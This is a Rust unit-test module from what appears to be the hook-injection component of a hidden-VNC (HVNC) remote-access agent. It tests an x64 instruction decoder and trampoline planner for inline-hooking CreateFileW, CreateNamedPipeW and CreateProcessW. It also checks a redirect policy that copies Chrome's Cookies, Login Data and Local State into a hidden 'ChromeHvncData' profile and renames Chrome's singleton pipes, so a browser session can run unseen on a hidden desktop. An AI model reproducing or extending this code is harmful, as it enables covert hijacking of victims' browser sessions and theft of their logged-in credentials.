pub fn remove() -> Result<String, String> {
    win::remove()
}

// ── Tests (pure engine; runs on every build host) ──────────────────────

#[cfg(test)]
mod tests {

    // Pin the zero-resolve guard convention: resolve_ptr returns 0 when
    // an export cannot be resolved; every wrapper in this file bails with
    // a type-appropriate failure value instead of transmuting+calling
    // address 0 (instant AV).
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0), "zero pointer is the only unresolved sentinel");
        assert!(!unresolved(1));
        assert!(!unresolved(usize::MAX));

        // The detours load their trampoline from an AtomicUsize and now
        // bail on 0 (teardown raced a mid-flight call) instead of jumping
        // to address 0: CreateFileW/CreateNamedPipeW fail with
        // INVALID_HANDLE_VALUE (-1) and CreateProcessW with FALSE (0),
        // each API's own failure value.
        const INVALID_HANDLE: isize = -1;
        assert_ne!(INVALID_HANDLE, 0isize);
    }
    use super::*;

    // Classic Windows x64 prologue shapes.
    #[test]
    fn decoder_common_prologue_lengths() {
        // mov edi, edi (hot-patch point)
        assert_eq!(x64_insn_len(&[0x8B, 0xFF]), Some(2));
        // push rbp
        assert_eq!(x64_insn_len(&[0x55]), Some(1));
        // mov rbp, rsp
        assert_eq!(x64_insn_len(&[0x48, 0x8B, 0xEC]), Some(3));
        // sub rsp, 0x28
        assert_eq!(x64_insn_len(&[0x48, 0x83, 0xEC, 0x28]), Some(4));
        // endbr64
        assert_eq!(x64_insn_len(&[0xF3, 0x0F, 0x1E, 0xFA]), Some(4));
        // mov rax, imm64
        assert_eq!(x64_insn_len(&[0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0]), Some(10));
        // push imm32
        assert_eq!(x64_insn_len(&[0x68, 1, 2, 3, 4]), Some(5));
        // nop
        assert_eq!(x64_insn_len(&[0x90]), Some(1));
        // mov r/m64, imm32 (C7 /0 with modrm)
        assert_eq!(x64_insn_len(&[0x48, 0xC7, 0xC0, 1, 0, 0, 0]), Some(7));
        // mov rax, [rbx+0x10]
        assert_eq!(x64_insn_len(&[0x48, 0x8B, 0x43, 0x10]), Some(4));
        // test eax, eax
        assert_eq!(x64_insn_len(&[0x85, 0xC0]), Some(2));
        // ret
        assert_eq!(x64_insn_len(&[0xC3]), Some(1));
        // xor eax, eax
        assert_eq!(x64_insn_len(&[0x31, 0xC0]), Some(2));
        // lea rcx, [rsp+8]
        assert_eq!(x64_insn_len(&[0x48, 0x8D, 0x4C, 0x24, 0x08]), Some(5));
        // movzx eax, byte [rcx]
        assert_eq!(x64_insn_len(&[0x0F, 0xB6, 0x01]), Some(3));
    }

    #[test]
    fn decoder_flags_rip_relative_and_branches() {
        // mov rax, [rip + 0x1234]
        let info = x64_insn_info(&[0x48, 0x8B, 0x05, 0x34, 0x12, 0x00, 0x00]).unwrap();
        assert_eq!(info.len, 7);
        assert!(info.rip_relative);
        // jmp qword [rip + 0] (our own abs jump encoding)
        let info = x64_insn_info(&[0xFF, 0x25, 0, 0, 0, 0]).unwrap();
        assert_eq!(info.len, 6);
        assert!(info.rip_relative);
        // call rel32
        let info = x64_insn_info(&[0xE8, 0, 0, 0, 0]).unwrap();
        assert_eq!(info.len, 5);
        assert!(info.rel_branch);
        // jz rel8
        assert!(x64_insn_info(&[0x74, 0x05]).unwrap().rel_branch);
        // jz rel32 (0F 84)
        let info = x64_insn_info(&[0x0F, 0x84, 0, 0, 0, 0]).unwrap();
        assert_eq!(info.len, 6);
        assert!(info.rel_branch);
    }

    #[test]
    fn decoder_fails_closed_on_unknown_and_truncated() {
        // 0x62 (EVEX prefix in 64-bit) is outside the subset.
        assert_eq!(x64_insn_len(&[0x62, 0x01]), None);
        // Truncated instruction.
        assert_eq!(x64_insn_len(&[0x48]), None);
        assert_eq!(x64_insn_len(&[]), None);
    }

    #[test]
    fn trampoline_plan_steals_whole_instructions() {
        // push rbp ; mov rbp,rsp ; sub rsp,0x28 -> 1+3+4 = 8 >= 5
        let code = [0x55, 0x48, 0x8B, 0xEC, 0x48, 0x83, 0xEC, 0x28];
        assert_eq!(plan_trampoline(&code, 5), Some(8));
        // Need 14: 1+3+4 = 8 < 14 -> decoder hits end of slice -> None.
        assert_eq!(plan_trampoline(&code, 14), None);
        let code14 = [
            0x55, 0x48, 0x8B, 0xEC, 0x48, 0x83, 0xEC, 0x28, // 8
            0x48, 0x89, 0x4D, 0x10, // mov [rbp+0x10], rcx (4) = 12
            0x48, 0x89, 0x55, 0x18, // mov [rbp+0x18],rdx (4) = 16
        ];
        assert_eq!(plan_trampoline(&code14, 14), Some(16));
    }

    #[test]
    fn trampoline_plan_refuses_rip_relative_prologue() {
        // mov rax, [rip+x] inside the stolen window must refuse the hook.
        let code = [0x48, 0x8B, 0x05, 0, 0, 0, 0, 0x55, 0x48, 0x8B, 0xEC, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90];
        assert_eq!(plan_trampoline(&code, 14), None);
        // Same for a relative branch.
        let code2 = [0xE8, 0, 0, 0, 0, 0x55, 0x48, 0x8B, 0xEC, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90];
        assert_eq!(plan_trampoline(&code2, 14), None);
    }

    #[test]
    fn jmp_abs64_encoding_layout() {
        let j = encode_jmp_abs64(0x0000_7FF6_1234_5678);
        assert_eq!(&j[..6], &[0xFF, 0x25, 0, 0, 0, 0]);
        assert_eq!(&j[6..], &0x0000_7FF6_1234_5678u64.to_le_bytes());
        // Round-trip: the decoder sees FF 25 as a 6-byte RIP-relative jmp.
        let info = x64_insn_info(&j).unwrap();
        assert_eq!(info.len, 6);
        assert!(info.rip_relative);
    }

    #[test]
    fn jmp_rel32_range_check() {
        let j = encode_jmp_rel32(0x1000, 0x2000).unwrap();
        assert_eq!(j[0], 0xE9);
        assert_eq!(i32::from_le_bytes(j[1..].try_into().unwrap()), 0x2000 - 0x1000 - 5);
        assert!(encode_jmp_rel32(0x1_0000_0000, 0x1_0000_0005).is_some());
        assert!(encode_jmp_rel32(0, 0x1_0000_0000).is_none()); // >2 GiB away
    }

    fn policy() -> RedirectPolicy {
        RedirectPolicy {
            orig_root: r"C:\Users\u\AppData\Local\Google\Chrome\User Data".into(),
            copy_root: r"C:\Users\u\AppData\Local\Google\Chrome\User Data\ChromeHvncData".into(),
            pipe_from: "chrome".into(),
            pipe_to: "hvnc7f2a".into(),
        }
    }

    #[test]
    fn redirect_singleton_and_credential_files() {
        let p = policy();
        let base = r"C:\Users\u\AppData\Local\Google\Chrome\User Data";
        for rel in [
            "SingletonLock",
            "SingletonCookie",
            "SingletonSocket",
            r"Default\Cookies",
            r"Default\Login Data",
            r"Default\Preferences",
            "Local State",
            r"Default\Network\Cookies",
        ] {
            let src = format!(r"{}\{}", base, rel);
            let dst = redirect_file_path(&p, &src).unwrap_or_else(|| panic!("{} should redirect", rel));
            assert!(dst.starts_with(&p.copy_root), "{} -> {}", src, dst);
        }
        // Unrelated files under the profile are NOT redirected.
        assert!(redirect_file_path(&p, &format!(r"{}\Default\Cache\data_0", base)).is_none());
        // Files outside the profile are NOT redirected.
        assert!(redirect_file_path(&p, r"C:\Windows\System32\kernel32.dll").is_none());
        // Case-insensitive and slash-shape agnostic.
        let mixed = format!("{}/singletonlock", base.replace('\\', "/").to_lowercase());
        assert!(redirect_file_path(&p, &mixed).is_some());
        // Traversal outside the root never redirects.
        assert!(redirect_file_path(&p, &format!(r"{}\..\Other\Cookies", base)).is_none());
    }

    #[test]
    fn redirect_singleton_pipes() {
        let p = policy();
        assert_eq!(
            redirect_pipe_path(&p, r"\\.\pipe\chrome.1234.sync").as_deref(),
            Some(r"\\.\pipe\hvnc7f2a.1234.sync")
        );
        assert_eq!(
            redirect_pipe_path(&p, r"\\.\pipe\chrome_singleton").as_deref(),
            Some(r"\\.\pipe\hvnc7f2a_singleton")
        );
        // Name boundary: "chromium" must NOT match the "chrome" prefix.
        assert!(redirect_pipe_path(&p, r"\\.\pipe\chromium.55").is_none());
        assert!(redirect_pipe_path(&p, r"\\.\pipe\msedge.1").is_none());
    }

    #[test]
    fn hook_config_wire_roundtrip_and_guardrail() {
        let cfg = HookConfig {
            force: false,
            target_exes: vec!["chrome.exe".into(), "msedge.exe".into()],
            desktop: "d1234".into(),
            policy: policy(),
        };
        let back = HookConfig::from_wire_json(&cfg.to_wire_json()).unwrap();
        assert_eq!(cfg, back);
        assert!(back.permits_process("chrome.exe"));
        assert!(back.permits_process("CHROME.EXE"), "image names are compared case-insensitively");
        assert!(!cfg.permits_process("svchost.exe"));
        let forced = HookConfig { force: true, ..cfg.clone() };
        assert!(forced.permits_process("anything.exe"));
    }

    #[test]
    fn hook_config_parse_rejects_empty_roots() {
        let bad = serde_json::json!([false, ["chrome.exe"], "d1", "", "X", "chrome", "h"]);
        let arg = BASE64.encode(bad.to_string().as_bytes());
        assert!(parse_hook_config(&arg).is_err());
        let good = HookConfig {
            force: true,
            target_exes: vec![],
            desktop: "d1".into(),
            policy: policy(),
        };
        let arg = BASE64.encode(good.to_wire_json().to_string().as_bytes());
        assert!(parse_hook_config(&arg).is_ok());
    }
}
